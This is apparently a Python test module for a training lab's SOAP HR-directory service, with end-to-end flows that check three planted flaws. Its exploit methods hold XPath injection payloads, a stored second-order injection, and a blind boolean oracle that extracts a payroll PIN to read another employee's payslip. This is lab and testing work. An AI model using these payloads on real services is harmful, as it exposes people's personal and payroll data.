"""End-to-end flows of the SOAP labs on the people service (SOAP-01, SOAP-04, SOAP-08). Merged into FLOWS by test_labs.py.

Each flow calls /soap/HRDirectory through the gateway with jordan.reyes's API token, exactly as the walkthroughs
do. Values are written as XML character data (`<` as `&lt;`), as any SOAP client would."""
from __future__ import annotations

import re

from flows_common import TokenFlow, extract, secret_spec

HR = "urn:nexacorp:hr:2023"
LEGACY_NS = "http://hr.nexacorp.example/2019/"
LEGACY_ACTION = "http://hr.nexacorp.example/2019/VerifyEmployee"


def xml_text(value: str) -> str:
    return value.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")


def operation(name: str, fields: dict, ns: str = HR, prefix: str = "hr") -> str:
    children = "".join(f"<{prefix}:{k}>{xml_text(v)}</{prefix}:{k}>" for k, v in fields.items())
    return f'<{prefix}:{name} xmlns:{prefix}="{ns}">{children}</{prefix}:{name}>'


def values(text: str, name: str) -> list[str]:
    return re.findall(rf"<[\w.-]+:{name}>([^<]*)</[\w.-]+:{name}>", text)


class HRFlow(TokenFlow):
    def call(self, p, name: str, fields: dict, version: str = "1.1"):
        return p.soap("HRDirectory", f"{HR}#{name}", operation(name, fields), self.token(p), version)


class Soap01(HRFlow):
    PAYLOAD = "zz') or @id='E0868' or contains(name/display,'zz"

    def legit(self, p):
        wsdl = p.get("/soap/HRDirectory?wsdl")
        assert wsdl.status_code == 200 and f"{HR}#FindEmployees" in wsdl.text and "{{ADDRESS}}" not in wsdl.text
        r = self.call(p, "FindEmployees", {"departmentCode": "ENG", "nameContains": "a"})
        assert r.status_code == 200 and r.headers["Content-Type"].startswith("text/xml"), r.text
        assert int(values(r.text, "count")[0]) > 0 and "Samuel Adeyemi" not in r.text

    def exploit(self, p):
        r = self.call(p, "FindEmployees", {"departmentCode": "ENG", "nameContains": self.PAYLOAD})
        return r.status_code == 200 and "Samuel Adeyemi" in r.text


class Soap04(HRFlow):
    PIN_PATH = "/directory/employee[@id='E1004']/payroll/@pin"

    def verify(self, p, employee_id: str, dob: str, legacy: bool = False):
        if legacy:
            body = operation("VerifyEmployee", {"employeeId": employee_id, "dateOfBirth": dob}, LEGACY_NS, "v1")
            return p.soap("HRDirectory", LEGACY_ACTION, body, self.token(p))
        return self.call(p, "VerifyEmployee", {"employeeId": employee_id, "dateOfBirth": dob})

    def payslip(self, p, pin: str):
        return self.call(p, "GetPayslip", {"employeeId": "E1004", "period": "2026-11", "payrollPin": pin})

    def legit(self, p):
        for legacy in (False, True):
            assert values(self.verify(p, "E1104", "1992-04-17", legacy).text, "verified") == ["true"]
            assert values(self.verify(p, "E1104", "1992-04-18", legacy).text, "verified") == ["false"]
        r = self.verify(p, "E1104", "x' or 'a'='a")              # the 2023 action validates in both builds
        assert r.status_code == 500 and "YYYY-MM-DD" in r.text
        r = self.payslip(p, "00000000")
        assert r.status_code == 500 and "not valid" in r.text and "Daniel Whitcombe" not in r.text

    def oracle(self, p, cond: str) -> bool:
        r = self.verify(p, "E1004", f"x' or ({cond}) and 'a'='a", legacy=True)
        return r.status_code == 200 and values(r.text, "verified") == ["true"]

    def exploit(self, p):
        assert self.oracle(p, "'a'='a'") and not self.oracle(p, "'a'='b'")
        s = secret_spec("soap-hr-legacy-soapaction")
        pin = extract(lambda c: self.oracle(p, c), self.PIN_PATH, s["alphabet"], s["length"])
        r = self.payslip(p, pin)
        return r.status_code == 200 and "Daniel Whitcombe" in r.text and bool(values(r.text, "net"))


class Soap08(HRFlow):
    PAYLOAD = "zz') or @id='E0870' or contains(title,'zz"

    def update(self, p, value: str, version: str):
        return self.call(p, "UpdateDirectoryProfile", {"teamFilter": value}, version)

    def legit(self, p):
        r = self.update(p, "Analyst", "1.1")
        assert r.status_code == 200 and values(r.text, "saved") == ["true"], r.text
        team = self.call(p, "GetMyTeam", {})
        assert team.status_code == 200 and "Jordan Reyes" in team.text and "Diego Ramirez" not in team.text
        r = self.update(p, self.PAYLOAD, "1.1")                  # the SOAP 1.1 binding validates in both builds
        assert r.status_code == 500 and "letters and spaces" in r.text
        r = self.update(p, "Analyst", "1.2")
        assert r.status_code == 200 and r.headers["Content-Type"].startswith("application/soap+xml"), r.text

    def exploit(self, p):
        r = self.update(p, self.PAYLOAD, "1.2")
        assert "Diego Ramirez" not in r.text                     # nothing happens when it is stored
        team = self.call(p, "GetMyTeam", {})
        return team.status_code == 200 and "Diego Ramirez" in team.text


FLOWS: dict = {
    "soap-hr-find-employees": Soap01(),
    "soap-hr-legacy-soapaction": Soap04(),
    "soap-hr-profile-soap12": Soap08(),
}
